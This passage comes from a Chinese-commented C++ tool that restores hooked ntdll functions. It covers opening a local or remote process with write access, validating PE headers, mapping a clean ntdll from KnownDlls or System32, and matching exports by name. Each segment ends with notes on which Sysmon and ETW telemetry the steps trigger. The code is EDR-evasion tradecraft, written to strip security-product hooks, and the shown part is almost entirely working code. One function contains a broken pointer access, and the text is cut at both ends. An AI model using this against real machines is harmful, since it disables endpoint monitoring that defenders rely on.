bool protectPages(const Target& t, uint64_t addr, SIZE_T len, DWORD prot, DWORD& oldProt) {
    return (t.isSelf ? VirtualProtect(reinterpret_cast<LPVOID>(addr), len, prot, &oldProt)
                     : VirtualProtectEx(t.process, reinterpret_cast<LPVOID>(addr), len, prot, &oldProt)) != FALSE;
}
// localNtdllIsSystem32：核对本进程 ntdll 完整路径等于系统目录下的 ntdll.dll，防搜索顺序劫持模块。
bool localNtdllIsSystem32(HMODULE mod) {
    wchar_t path[MAX_PATH] = {}, sys[MAX_PATH] = {};
    if (!mod || !GetModuleFileNameW(mod, path, MAX_PATH) || !GetSystemDirectoryW(sys, MAX_PATH)) return false;
    std::wstring p(path), s(sys);
    auto low = [](wchar_t c) { return static_cast<wchar_t>(std::towlower(c)); };
    std::transform(p.begin(), p.end(), p.begin(), low);
    std::transform(s.begin(), s.end(), s.begin(), low);
    if (s.empty() || s.back() != L'\\') s += L'\\';
    return p == s + L"ntdll.dll";
}
// findRemoteNtdllBase：用 Toolhelp 快照在 pid 进程模块列表中查 ntdll.dll 基址；快照失败抛系统错误，找不到抛 E_VERIFY(3)。
void findRemoteNtdllBase(uint32_t pid, uint64_t& base) {
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPMODULE | TH32CS_SNAPMODULE32, pid);
    if (snap == INVALID_HANDLE_VALUE) throw makeWin32Error(GetLastError(), "CreateToolhelp32Snapshot");
    MODULEENTRY32W me{}; me.dwSize = sizeof(me); bool found = false;
    for (BOOL ok = Module32FirstW(snap, &me); ok; ok = Module32NextW(snap, &me)) {
        if (_wcsicmp(me.szModule, L"ntdll.dll") == 0) { base = reinterpret_cast<uint64_t>(me.modBaseAddr); found = true; break; }
    }
    CloseHandle(snap);
    if (!found) throw CardError(3, "E_VERIFY", "ntdll.dll not found in target module snapshot");
}
// openTarget：按当前进程或跨进程模式打开目标、校验非 WOW64 并写入 t.ntdllBase；权限拒绝归 E_PERM(4)，PID 不存在归 E_NOT_FOUND(1)。
void openTarget(const RuntimeConfig& cfg, Target& t) {
#ifndef _WIN64
    throw CardError(3, "E_VERIFY", "x64 build required");
#endif
    t.pid = cfg.targetPid;
    t.isSelf = (cfg.targetPid == 0 || cfg.targetPid == GetCurrentProcessId());
    BOOL wow64 = FALSE;
    if (t.isSelf) {
        HMODULE mod = GetModuleHandleW(L"ntdll.dll");
        if (!mod) throw CardError(2, "E_INTERNAL", "GetModuleHandleW ntdll failed");
        if (!localNtdllIsSystem32(mod)) throw CardError(3, "E_VERIFY", "loaded ntdll path is not System32 ntdll.dll");
        if (!IsWow64Process(GetCurrentProcess(), &wow64) || wow64) throw CardError(3, "E_VERIFY", "WOW64 target unsupported");
        t.ntdllBase = reinterpret_cast<uint64_t>(mod);
        return;
    }
    // 自检只申请查询+读（0x410）；恢复才追加 VM_OPERATION|VM_WRITE（合计 0x438）
    DWORD access = cfg.selftest ? (PROCESS_QUERY_INFORMATION | PROCESS_VM_READ)
                                : (PROCESS_QUERY_INFORMATION | PROCESS_VM_READ |
                                   PROCESS_VM_OPERATION | PROCESS_VM_WRITE);
    t.process = OpenProcess(access, FALSE, cfg.targetPid);
    if (!t.process) {
        DWORD e = GetLastError();
        if (e == ERROR_INVALID_PARAMETER) throw CardError(1, "E_NOT_FOUND", "target PID is not running");
        throw makeWin32Error(e, "OpenProcess");
    }
    if (!IsWow64Process(t.process, &wow64) || wow64) throw CardError(3, "E_VERIFY", "remote target is WOW64 or WOW64 query failed");
    findRemoteNtdllBase(cfg.targetPid, t.ntdllBase);
}
```
条件：见卡头前提；跨进程目标须为已授权靶场 PID 且调用方已传 `--allow-cross-process`；跨进程模式在恢复时须具备 `0x438` 句柄访问掩码（PPL 进程会被系统拒绝）。
检测/噪声：本进程路径只调 `GetModuleHandleW`/`VirtualQuery`/`memcpy`；跨进程打开句柄会触发 Sysmon EID 10 `ProcessAccess`（`GrantedAccess` 为 `0x410` 或 `0x438`）与 ETW-TI 句柄/读写事件，`findRemoteNtdllBase` 创建模块快照可被句柄/快照遥测观察。

### 7. CleanView RAII、PE 头节表解析与干净视图 RVA 地址换算

本段定义干净映射 RAII 容器 `CleanView`（支持 `swap` 提交候选映射，失败回退时旧视图在局部对象析构中自动卸载）与纯 PE 头解析 `parsePeHeaders`。`cleanPtr` 是本卡正确性的核心：对 `NtMapViewOfSection` 映像视图直接用 `rva`，对 `MapViewOfFile` 文件视图改用 `PointerToRawData + (rva - VirtualAddress)`，并同时核对节范围、原始数据长度与视图总长度。

`readTargetPe` 通过 `readBytes` 读取目标侧 PE 头，保证跨进程与本地走同一套 PE 结构校验。
```cpp
// ntdll逐函数脱钩恢复.cpp 第 7/14 段：CleanView RAII、PE 头节表解析与干净视图 RVA 地址换算
// CleanView：干净副本视图与其句柄的非拷贝 RAII 容器；isImageView 区分 SEC_IMAGE 映像布局与 MapViewOfFile 原始文件布局。
struct CleanView {
    const BYTE* base = nullptr; SIZE_T viewSize = 0;
    HANDLE section = nullptr, file = nullptr, mapping = nullptr;
    bool isImageView = false; PFN_NT_UNMAP_VIEW pfnUnmap = nullptr;
    CleanView() = default;
    CleanView(const CleanView&) = delete;
    CleanView& operator=(const CleanView&) = delete;
    // swap：与另一 CleanView 交换全部资源所有权，用于候选源验证通过后再提交到外层视图。
    void swap(CleanView& o) {
        std::swap(base, o.base); std::swap(viewSize, o.viewSize);
        std::swap(section, o.section); std::swap(file, o.file); std::swap(mapping, o.mapping);
        std::swap(isImageView, o.isImageView); std::swap(pfnUnmap, o.pfnUnmap);
    }
    // reset：先卸载视图再关闭映射、文件、节句柄并清空字段；幂等，析构自动调用，不抛异常。
    void reset() {
        if (base) {
            if (isImageView && pfnUnmap) pfnUnmap(GetCurrentProcess(), const_cast<BYTE*>(base));
            else UnmapViewOfFile(base);
        }
        if (mapping) CloseHandle(mapping);
        if (file) CloseHandle(file);
        if (section) CloseHandle(section);
        base = nullptr; viewSize = 0; section = file = mapping = nullptr; isImageView = false;
    }
    ~CleanView() { reset(); }
};
// PeInfo：校验后的 PE 关键头字段与节表副本；同时保存 Clean 侧重定位与导出目录 RVA/大小。
struct PeInfo {
    uint16_t machine = 0, numberOfSections = 0;
    uint32_t timeDateStamp = 0, sizeOfImage = 0, sizeOfHeaders = 0;
    uint32_t exportRva = 0, exportSize = 0, relocRva = 0, relocSize = 0;
    uint64_t preferredBase = 0;
    std::vector<IMAGE_SECTION_HEADER> sections;
};
// parsePeHeaders：从连续头部缓冲 h（长度 n）解析并严格校验 x64 PE 头与节表边界；任何损坏抛 E_VERIFY(3)。
PeInfo parsePeHeaders(const BYTE* h, SIZE_T n) {
    if (!h || n < sizeof(IMAGE_DOS_HEADER)) throw CardError(3, "E_VERIFY", "PE header buffer too small");
    IMAGE_DOS_HEADER dos{}; std::memcpy(&dos, h, sizeof(dos));
    if (dos.e_magic != IMAGE_DOS_SIGNATURE || dos.e_lfanew <= 0 ||
        static_cast<uint64_t>(dos.e_lfanew) + sizeof(IMAGE_NT_HEADERS64) > n)
        throw CardError(3, "E_VERIFY", "invalid DOS header or e_lfanew");
    IMAGE_NT_HEADERS64 nt{};
    // 先整块复制 NT 头，避免跨页未对齐结构体直接解引用
    std::memcpy(&nt, h + dos.e_lfanew, sizeof(nt));
    uint64_t secOff = static_cast<uint64_t>(dos.e_lfanew) + sizeof(DWORD) +
                      sizeof(IMAGE_FILE_HEADER) + nt.FileHeader.SizeOfOptionalHeader;
    uint64_t secBytes = static_cast<uint64_t>(nt.FileHeader.NumberOfSections) * sizeof(IMAGE_SECTION_HEADER);
    if (nt.Signature != IMAGE_NT_SIGNATURE || nt.OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC ||
        nt.FileHeader.Machine != IMAGE_FILE_MACHINE_AMD64 || !nt.FileHeader.NumberOfSections ||
        nt.FileHeader.NumberOfSections > kMaxSections || secOff + secBytes > n ||
        nt.OptionalHeader.SizeOfImage == 0 || nt.OptionalHeader.SizeOfHeaders < sizeof(IMAGE_DOS_HEADER) ||
        nt.OptionalHeader.SizeOfHeaders > nt.OptionalHeader.SizeOfImage ||
        nt.OptionalHeader.NumberOfRvaAndSizes <= IMAGE_DIRECTORY_ENTRY_EXPORT)
        throw CardError(3, "E_VERIFY", "unsupported or corrupt x64 PE headers");
    PeInfo pe; pe.machine = nt.FileHeader.Machine; pe.numberOfSections = nt.FileHeader.NumberOfSections;
    pe.timeDateStamp = nt.FileHeader.TimeDateStamp; pe.sizeOfImage = nt.OptionalHeader.SizeOfImage;
    pe.sizeOfHeaders = nt.OptionalHeader.SizeOfHeaders; pe.preferredBase = nt.OptionalHeader.ImageBase;
    pe.exportRva = nt.OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress;
    pe.exportSize = nt.OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].Size;
    if (nt.OptionalHeader.NumberOfRvaAndSizes > IMAGE_DIRECTORY_ENTRY_BASERELOC) {
        pe.relocRva = nt.OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC].VirtualAddress;
        pe.relocSize = nt.OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC].Size;
    }
    const BYTE* shBase = h + secOff;  // secOff 已确认 secBytes 落在 n 内
    for (uint16_t i = 0; i < pe.numberOfSections; ++i) {
        IMAGE_SECTION_HEADER s{}; std::memcpy(&s, shBase + static_cast<SIZE_T>(i) * sizeof(s), sizeof(s));
        pe.sections.push_back(s);
    }
    return pe;
}
// sectionOf：按 VirtualAddress 起、max(VirtualSize, SizeOfRawData) 为跨度的区间找 rva 所属节；不在任何节返回 nullptr。
const IMAGE_SECTION_HEADER* sectionOf(const PeInfo& pe, uint32_t rva) {
    for (const auto& s : pe.sections) {
        uint64_t start = s.VirtualAddress, span = std::max<uint32_t>(s.VirtualSize, s.SizeOfRawData);
        if (rva >= start && static_cast<uint64_t>(rva) < start + span) return &s;
    }
    return nullptr;
}
// isExecCodeRva：判断 RVA 是否落在带 IMAGE_SCN_MEM_EXECUTE 标志的可执行节内。
bool isExecCodeRva(const PeInfo& pe, uint32_t rva) {
    const IMAGE_SECTION_HEADER* s = sectionOf(pe, rva);
    return s && (s->Characteristics & IMAGE_SCN_MEM_EXECUTE) != 0;
}
// cleanPtr：把干净视图中的 RVA+n 换算为本地可读指针；映像视图直接用 RVA，文件视图按 PointerToRawData 偏移换算，越界返回 nullptr。
const BYTE* cleanPtr(const CleanView& v, const PeInfo& pe, uint32_t rva, SIZE_T n) {
    if (!v.base || !n || static_cast<uint64_t>(rva) + n > 0x100000000ULL) return nullptr;
    uint64_t off = rva;
    if (rva < pe.sizeOfHeaders) {
        if (static_cast<uint64_t>(rva) + n > pe.sizeOfHeaders) return nullptr;
    } else {
        const IMAGE_SECTION_HEADER* s = sectionOf(pe, rva);
        if (!s) return nullptr;
        uint64_t delta = static_cast<uint64_t>(rva) - s->VirtualAddress;
        if (v.isImageView) {
            uint64_t span = std::max<uint32_t>(s.VirtualSize, s.SizeOfRawData);
            if (delta + n > span || static_cast<uint64_t>(rva) + n > pe.sizeOfImage) return nullptr;
            off = rva;
        } else {
            if (delta + n > s.SizeOfRawData) return nullptr;
            off = static_cast<uint64_t>(s.PointerToRawData) + delta;
        }
    }
    if (off + n > v.viewSize) return nullptr;
    return v.base + off;
}
// readCleanPe：直接读取干净视图起始处（映像与文件布局的 DOS/NT/节表头都连续位于偏移 0）解析 PeInfo。
PeInfo readCleanPe(const CleanView& v) {
    return parsePeHeaders(v.base, std::min<SIZE_T>(v.viewSize, 65536));
}
// peLayoutMatches：核对两侧 ntdll 的 TimeDateStamp、SizeOfImage 与每节 RVA/VirtualSize 一致，防跨补丁版本误恢复。
bool peLayoutMatches(const PeInfo& a, const PeInfo& b) {
    if (a.machine != b.machine || a.timeDateStamp != b.timeDateStamp ||
        a.sizeOfImage != b.sizeOfImage || a.numberOfSections != b.numberOfSections) return false;
    for (size_t i = 0; i < a.sections.size(); ++i)
        if (a.sections[i].VirtualAddress != b.sections[i].VirtualAddress ||
            a.sections[i].VirtualSize != b.sections[i].VirtualSize) return false;
    return true;
}
// readTargetPe：通过 readBytes 读取目标进程 ntdll 头页并调用 parsePeHeaders；回填 t.ntdllSize 由调用方记录。
PeInfo readTargetPe(const Target& t) {
    BYTE dosBuf[64]{}; readBytes(t, t.ntdllBase, dosBuf, sizeof(dosBuf));
    int32_t lfanew = 0; std::memcpy(&lfanew, dosBuf + 0x3C, sizeof(lfanew));
    uint16_t magic = 0; std::memcpy(&magic, dosBuf, sizeof(magic));
    if (magic != IMAGE_DOS_SIGNATURE || lfanew <= 0 || lfanew > 65536)
        throw CardError(3, "E_VERIFY", "target ntdll DOS header invalid");
    SIZE_T want = static_cast<SIZE_T>(lfanew) + sizeof(IMAGE_NT_HEADERS64) + kMaxSections * sizeof(IMAGE_SECTION_HEADER);
    want = std::min<SIZE_T>(65536, std::max<SIZE_T>(4096, want));
    std::vector<BYTE> hdr(want); readBytes(t, t.ntdllBase, hdr.data(), hdr.size());
    return parsePeHeaders(hdr.data(), hdr.size());
}
```
条件：见卡头前提；`CleanView` 不可拷贝，外层 `v` 与候选 `cand` 通过 `swap` 转移资源；`readTargetPe` 要求目标 ntdll 头部前 64 KiB 可读（正常映像头都在首个提交页内）。
检测/噪声：本进程本地读取直接 `memcpy`；跨进程 `readTargetPe` 产生对目标 ntdll 头页（前数 KiB）的 `ReadProcessMemory` 读取，可被 ETW-TI `ReadVirtualMemory`（若该 build 提供）或 EDR 回调观察，无写入行为。

### 8. KnownDlls 与 System32 文件干净映射及回退获取

本段实现两条干净来源：KnownDlls 走 `NtOpenSection` + `NtMapViewOfSection(PAGE_READONLY)`（映像节对象本身已是 `SEC_IMAGE`，直接映射即得映像布局视图，用 `ViewUnmap` 不传给子进程）；System32 走 `ExpandEnvironmentStringsW` 展开 `%SystemRoot%\System32\ntdll.dll` 后 `CreateFileW` + `CreateFileMappingW(PAGE_READONLY)` + `MapViewOfFile(FILE_MAP_READ)`。`acquireCleanSource` 在候选局部 `CleanView` 上完成映射与 PE 版本核对，成功才 `swap` 提交，失败按策略回退或抛出。

回退过程中的第一次失败记 WARN `source.fallback`；最后一次候选失败原样上抛具体错误码与短码。
```cpp
// ntdll逐函数脱钩恢复.cpp 第 8/14 段：KnownDlls 与 System32 文件干净映射及回退获取
// resolveNtApi：从已加载 ntdll 解析三个原生函数指针；不调用 Nt* 业务函数本身，仅解析地址用于映射/卸载本地干净视图。
NtApi resolveNtApi(HMODULE ntdll) {
    if (!ntdll) throw CardError(2, "E_INTERNAL", "local ntdll handle is null");
    NtApi api;
    api.openSection = reinterpret_cast<PFN_NT_OPEN_SECTION>(reinterpret_cast<void*>(GetProcAddress(ntdll, "NtOpenSection")));
    api.mapView = reinterpret_cast<PFN_NT_MAP_VIEW>(reinterpret_cast<void*>(GetProcAddress(ntdll, "NtMapViewOfSection")));
    api.unmapView = reinterpret_cast<PFN_NT_UNMAP_VIEW>(reinterpret_cast<void*>(GetProcAddress(ntdll, "NtUnmapViewOfSection")));
    if (!api.openSection || !api.mapView || !api.unmapView)
        throw CardError(2, "E_INTERNAL", "failed to resolve Nt section functions in ntdll");
    return api;
}
// openKnownView：以 0x5 权限 NtOpenSection(\KnownDlls\ntdll.dll) 并 NtMapViewOfSection 只读映射到本进程；失败抛映射后的 CardError。
void openKnownView(const NtApi& api, CleanView& v) {
    std::wstring name = L"\\KnownDlls\\ntdll.dll";
    NtUnicodeString us{}; us.Length = static_cast<USHORT>(name.size() * sizeof(wchar_t));
    us.MaximumLength = us.Length + sizeof(wchar_t); us.Buffer = &name[0];
    NtObjectAttributes oa{}; oa.Length = sizeof(oa); oa.ObjectName = &us;
    oa.Attributes = kObjCaseInsensitive;
    HANDLE hSec = nullptr; NTSTATUS st = api.openSection(&hSec, kSectionReadQuery, &oa);
    if (st < 0 || !hSec) throw makeNtError(st < 0 ? st : kStatusUnsuccessful, "NtOpenSection KnownDlls");
    PVOID base = nullptr; SIZE_T viewSize = 0;
    st = api.mapView(hSec, GetCurrentProcess(), &base, 0, 0, nullptr, &viewSize, kViewUnmap, 0, PAGE_READONLY);
    if (st < 0 || !base || !viewSize) {
        if (base) api.unmapView(GetCurrentProcess(), base);
        CloseHandle(hSec);
        throw makeNtError(st < 0 ? st : kStatusUnsuccessful, "NtMapViewOfSection KnownDlls");
    }
    v.section = hSec; v.base = static_cast<const BYTE*>(base); v.viewSize = viewSize;
    v.isImageView = true; v.pfnUnmap = api.unmapView;
}
// openSystem32FileView：CreateFileW 打开 %SystemRoot%\System32\ntdll.dll 后建 PAGE_READONLY 文件映射并 MapViewOfFile 只读视图。
void openSystem32FileView(CleanView& v) {
    wchar_t path[MAX_PATH] = {};
    DWORD n = ExpandEnvironmentStringsW(L"%SystemRoot%\\System32\\ntdll.dll", path, MAX_PATH);
    if (!n || n > MAX_PATH) throw CardError(2, "E_INTERNAL", "ExpandEnvironmentStringsW System32 path failed");
    HANDLE hf = CreateFileW(path, GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                            nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (hf == INVALID_HANDLE_VALUE) throw makeWin32Error(GetLastError(), "CreateFileW System32 ntdll");
    LARGE_INTEGER sz{};
    if (!GetFileSizeEx(hf, &sz)) { DWORD e = GetLastError(); CloseHandle(hf); throw makeWin32Error(e, "GetFileSizeEx ntdll"); }
    if (sz.QuadPart <= 0 || sz.QuadPart > 67108864LL) {  // 合理用户态 ntdll 文件体积上限 64 MiB，超出视为异常输入
        CloseHandle(hf);
        throw CardError(3, "E_VERIFY", "System32 ntdll file size implausible");
    }
    HANDLE hm = CreateFileMappingW(hf, nullptr, PAGE_READONLY, 0, 0, nullptr);
    if (!hm) { DWORD e = GetLastError(); CloseHandle(hf); throw makeWin32Error(e, "CreateFileMappingW"); }
    PVOID mv = MapViewOfFile(hm, FILE_MAP_READ, 0, 0, 0);
    if (!mv) {
        DWORD e = GetLastError(); CloseHandle(hm); CloseHandle(hf);
        throw makeWin32Error(e, "MapViewOfFile System32 ntdll");
    }
    v.file = hf; v.mapping = hm; v.base = static_cast<const BYTE*>(mv);
    v.viewSize = static_cast<SIZE_T>(sz.QuadPart); v.isImageView = false;
}
// acquireCleanSource：按 cfg.cleanSource 生成候选顺序，在局部 CleanView 中完成打开与版本核对后 swap 到输出 v；auto 失败自动回退。
void acquireCleanSource(const RuntimeConfig& cfg, const NtApi& api, const PeInfo& targetPe,
                        CleanView& v, PeInfo& cleanPe, std::string& usedSource) {
    std::vector<std::string> order = cfg.cleanSource == "auto" ? std::vector<std::string>{"known", "file"} :
                                     std::vector<std::string>{cfg.cleanSource};
    for (size_t i = 0; i < order.size(); ++i) {
        try {
            CleanView cand;  // 局部 RAII：本候选后续任一步抛错都自动卸载/关句柄，不污染外层 v
            if (order[i] == "known") openKnownView(api, cand); else openSystem32FileView(cand);
            PeInfo cp = readCleanPe(cand);
            if (!peLayoutMatches(cp, targetPe))
                throw CardError(3, "E_VERIFY", "clean ntdll TimeDateStamp/SizeOfImage/section layout differs from loaded target");
            v.swap(cand); cleanPe = std::move(cp); usedSource = order[i];
            emitLog(1, "INFO", "source.mapped", 0,
                    std::string("clean view mapped read-only: source=") + usedSource +
                    " layout=" + (v.isImageView ? "image" : "file"));
            return;
        } catch (const CardError& e) {
            if (i + 1 == order.size()) throw;  // 最后候选也失败：把具体退出码与短码交给 main 统一记 fatal
            emitLog(2, "WARN", "source.fallback", e.code, "clean source rejected; trying next candidate",
                    e.shortCode + ": " + e.detail);
        }
    }
}
```
条件：见卡头前提；KnownDlls 受对象 DACL 与当前会话命名空间约束；System32 文件映射期间句柄由 `CleanView` 持有至视图卸载后关闭；干净源必须与本进程/目标进程已加载 ntdll 同 build（`peLayoutMatches`），不匹配即拒用。
检测/噪声：KnownDlls 路径产生 `\KnownDlls\ntdll.dll` 句柄打开与 `SEC_IMAGE` 视图映射（PEB 模块列表不出现第二份 ntdll，但 VAD 中多出非 System32 路径的映像视图，Sysmon EID 7 通常不记录）；System32 路径产生 `ntdll.dll` 文件打开与读取（ETW Kernel-File / minifilter 可见），都可能被 EDR 关联到去钩/重映射准备动作。

### 9. 双侧导出表解析与按名字配对

本段分别从干净视图（`cleanPtr` + 逐字节有界读取名字）与目标进程（`readBytes` 批量读数组 + 分页边界读取名字）解析 `IMAGE_EXPORT_DIRECTORY`，得到名字到 RVA 的映射；转发导出用「RVA 落在导出目录区间」精确识别，非可执行节 RVA 也单独计数跳过。`pairCheckExports` 对干净侧代码导出按名字在目标 `allByName` 中查表，统计缺失名与 EAT RVA 不一致数。

同名 RVA 的别名合并与长度计算放在第 10 段，使解析与区间算法解耦并可独立自检。
```cpp
// ntdll逐函数脱钩恢复.cpp 第 9/14 段：双侧导出表解析与按名字配对
// readU16 / readU32：用 memcpy 做无对齐/别名 UB 的小端读取，供导出数组与重定位项使用。
uint16_t readU16(const BYTE* p) { uint16_t v = 0; std::memcpy(&v, p, 2); return v; }
uint32_t readU32(const BYTE* p) { uint32_t v = 0; std::memcpy(&v, p, 4); return v; }
// isForwarderRva：导出项 RVA 落在导出目录 [exportRva, exportRva+exportSize) 内即为转发字符串；用减法防加法溢出。
bool isForwarderRva(uint32_t rva, uint32_t exportRva, uint32_t exportSize) {
    return exportSize > 0 && rva >= exportRva && static_cast<uint64_t>(rva) - exportRva < exportSize;
}
// cleanNameAt：从干净视图读取以 NUL 结尾的 ASCII 导出名（≤128 字符），越界/无终止/非打印字符抛 E_VERIFY(3)。
std::string cleanNameAt(const CleanView& v, const PeInfo& pe, uint32_t nameRva) {
    std::string out;
    for (size_t i = 0; i < kMaxNameChars; ++i) {
        uint64_t rva64 = static_cast<uint64_t>(nameRva) + i;  // 64 位累加防 uint32 回绕
        if (rva64 >= pe.sizeOfImage) throw CardError(3, "E_VERIFY", "export name RVA overflow/outside image");
        const BYTE* p = cleanPtr(v, pe, static_cast<uint32_t>(rva64), 1);
        if (!p) throw CardError(3, "E_VERIFY", "export name RVA outside clean sections");
        if (*p == 0) return out;
        if (*p < 0x20 || *p > 0x7E) throw CardError(3, "E_VERIFY", "non-ASCII export name byte");
        out += static_cast<char>(*p);
    }
    throw CardError(3, "E_VERIFY", "export name exceeds 128 bytes");
}
// readTargetExportName：按页剩余字节分块读取目标进程导出名，避免跨页触发部分读失败；写入 out 返回是否成功终止。
bool readTargetExportName(const Target& t, uint32_t nameRva, uint32_t imageSize, std::string& out) {
    out.clear();
    SYSTEM_INFO si{}; GetSystemInfo(&si); uint64_t pageSize = si.dwPageSize;
    BYTE buf[64]{};
    while (out.size() < kMaxNameChars && static_cast<uint64_t>(nameRva) + out.size() < imageSize) {
        uint64_t rva = static_cast<uint64_t>(nameRva) + out.size(), addr = t.ntdllBase + rva;
        SIZE_T chunk = std::min<SIZE_T>(sizeof(buf), static_cast<SIZE_T>(pageSize - (addr & (pageSize - 1))));
        chunk = std::min<SIZE_T>(chunk, static_cast<SIZE_T>(imageSize - rva));
        chunk = std::min<SIZE_T>(chunk, kMaxNameChars - out.size());
        readBytes(t, addr, buf, chunk);
        for (SIZE_T j = 0; j < chunk; ++j) {
            if (buf[j] == 0) return true;
            if (buf[j] < 0x20 || buf[j] > 0x7E) return false;
            out += static_cast<char>(buf[j]);
        }
    }
    return false;
}
// ExportSummary：导出解析汇总；allByName 含全部名字项用于 EAT 配对核查，codeByName 只含非转发可执行导出。
struct ExportSummary {
    uint32_t namedTotal = 0, forwardedSkipped = 0, nonCodeSkipped = 0;
    std::map<std::string, uint32_t> codeByName, allByName;
};
// parseCleanExports：从干净视图解析 AddressOfNames/Ordinals/Functions 三张表并按名字填入 ExportSummary；表项损坏抛 E_VERIFY(3)。
ExportSummary parseCleanExports(const CleanView& v, const PeInfo& pe) {
    ExportSummary sum;
    if (!pe.exportRva || pe.exportSize < sizeof(IMAGE_EXPORT_DIRECTORY)) return sum;
    const BYTE* edp = cleanPtr(v, pe, pe.exportRva, sizeof(IMAGE_EXPORT_DIRECTORY));
    if (!edp) throw CardError(3, "E_VERIFY", "clean export directory not readable");
    IMAGE_EXPORT_DIRECTORY ed{}; std::memcpy(&ed, edp, sizeof(ed));
    if (ed.NumberOfNames > kMaxExportNames || !ed.NumberOfFunctions ||
        ed.NumberOfFunctions > kMaxExportNames * 16) throw CardError(3, "E_VERIFY", "clean export counts invalid");
    const BYTE* names = cleanPtr(v, pe, ed.AddressOfNames, static_cast<SIZE_T>(ed.NumberOfNames) * 4);
    const BYTE* ords = cleanPtr(v, pe, ed.AddressOfNameOrdinals, static_cast<SIZE_T>(ed.NumberOfNames) * 2);
    const BYTE* funcs = cleanPtr(v, pe, ed.AddressOfFunctions, static_cast<SIZE_T>(ed.NumberOfFunctions) * 4);
    if (!names || !ords || !funcs) throw CardError(3, "E_VERIFY", "clean export arrays not readable");
    for (uint32_t i = 0; i < ed.NumberOfNames; ++i) {
        std::string name = cleanNameAt(v, pe, readU32(names + i * 4));
        uint16_t ord = readU16(ords + static_cast<SIZE_T>(i) * 2);
        if (ord >= ed.NumberOfFunctions) throw CardError(3, "E_VERIFY", "export ordinal index out of range");
        uint32_t funcRva = readU32(funcs + static_cast<SIZE_T>(ord) * 4);
        sum.allByName[name] = funcRva; ++sum.namedTotal;
        if (isForwarderRva(funcRva, pe.exportRva, pe.exportSize)) ++sum.forwardedSkipped;
        else if (!isExecCodeRva(pe, funcRva)) ++sum.nonCodeSkipped;
        else sum.codeByName[name] = funcRva;
    }
    return sum;
}
// parseTargetExports：批量读取目标侧导出数组并按名字填入 ExportSummary；名字格式异常或计数损坏抛 E_VERIFY(3)。
ExportSummary parseTargetExports(const Target& t, const PeInfo& pe) {
    ExportSummary sum;
    if (!pe.exportRva || pe.exportSize < sizeof(IMAGE_EXPORT_DIRECTORY)) return sum;
    IMAGE_EXPORT_DIRECTORY ed{}; readBytes(t, t.ntdllBase + pe.exportRva, &ed, sizeof(ed));
    if (ed.NumberOfNames > kMaxExportNames || !ed.NumberOfFunctions ||
        ed.NumberOfFunctions > kMaxExportNames * 16) throw CardError(3, "E_VERIFY", "target export counts invalid");
    std::vector<BYTE> names(static_cast<SIZE_T>(ed.NumberOfNames) * 4);
    std::vector<BYTE> ords(static_cast<SIZE_T>(ed.NumberOfNames) * 2);
    std::vector<BYTE> funcs(static_cast<SIZE_T>(ed.NumberOfFunctions) * 4);
    readBytes(t, t.ntdllBase + ed.AddressOfNames, names.data(), names.size());
    readBytes(t, t.ntdllBase + ed.AddressOfNameOrdinals, ords.data(), ords.size());
    readBytes(t, t.ntdllBase + ed.AddressOfFunctions, funcs.data(), funcs.size());
    for (uint32_t i = 0; i < ed.NumberOfNames; ++i) {
        std::string name;
        if (!readTargetExportName(t, readU32(names.data() + i * 4), pe.sizeOfImage, name))
            throw CardError(3, "E_VERIFY", "target export name invalid");
        uint16_t ord = readU16(ords.data() + static_cast<SIZE_T>(i) * 2);
        if (ord >= ed.NumberOfFunctions) throw CardError(3, "E_VERIFY", "target export ordinal out of range");
        uint32_t funcRva = readU32(funcs.data() + static_cast<SIZE_T>(ord) * 4);
        sum.allByName[name] = funcRva; ++sum.namedTotal;
        if (isForwarderRva(funcRva, pe.exportRva, pe.exportSize)) ++sum.forwardedSkipped;
        else if (!isExecCodeRva(pe, funcRva)) ++sum.nonCodeSkipped;
        else sum.codeByName[name] = funcRva;
    }
    return sum;
}
// PairCheck：同名配对核查结果；missing 为干净代码导出在目标 EAT 中缺名数，eatMismatch 为同名但目标 RVA 不等于干净 RVA 数。
struct PairCheck { uint32_t missing = 0, eatMismatch = 0; };
// pairCheckExports：按名字把干净代码导出与目标全部名字导出配对，识别 EAT 被改或名字缺失（供正式模式写入前拒绝）。
PairCheck pairCheckExports(const ExportSummary& clean, const ExportSummary& target) {
    PairCheck pc;
    for (const auto& kv : clean.codeByName) {
        auto it = target.allByName.find(kv.first);
        if (it == target.allByName.end()) ++pc.missing;
        else if (it->second != kv.second) ++pc.eatMismatch;
    }
    return pc;
}
```
条件：见卡头前提；两侧 PE 已通过 `peLayoutMatches` 确认节表一致，导出名字与 RVA 数组读取均受 `kMaxExportNames` 与 RVA 边界约束；序号导出（无 `AddressOfNames` 名字项）不进入按名字集合。
检测/噪声：干净侧解析纯本地内存读取；目标侧批量读取导出表与逐名读取（每名字通常 1 次 `ReadProcessMemory`）在跨进程时增加 `ReadProcessMemory` 次数，可形成短暂的跨进程读内存事件簇。

### 10. 按地址排序计算函数长度与名单筛选

本段把 `codeByName` 按导出 RVA 分组以合并 `Nt*`/`Zw*` 等同地址别名，再对唯一递增的 RVA 序列调用纯函数 `computeSpanLengths`：区间右端取「下一个更大的导出 RVA」与「本可执行节末尾 RVA」的较小值。最后同时映射 `IMAGE_SCN_MEM_EXECUTE` 节区间，避免节尾函数跨进节间空隙或下一节。

`selectFunctionSpans` 把 `<FUNCTION_LIST>` 的名字映射回区间下标并用 `std::set` 去重排序，保证最终 `selected` 严格按 RVA 升序且互不重叠（每个区间对应唯一函数起点）。
```cpp
// ntdll逐函数脱钩恢复.cpp 第 10/14 段：按地址排序计算函数长度与名单筛选
// SpanSpec / FunctionSpan：前者为纯长度计算输出 [rva, rva+len)，后者附带来源导出名列表（含别名）。
struct SpanSpec { uint32_t rva, len; };
struct FunctionSpan { uint32_t rva, len; std::vector<std::string> names; };
// computeSpanLengths：输入严格递增去重的导出 RVA 与可执行节 [start,end) 列表，按下一导出地址与节尾截断计算长度，超 maxSpanBytes 跳过。
std::vector<SpanSpec> computeSpanLengths(const std::vector<uint32_t>& sortedRvas,
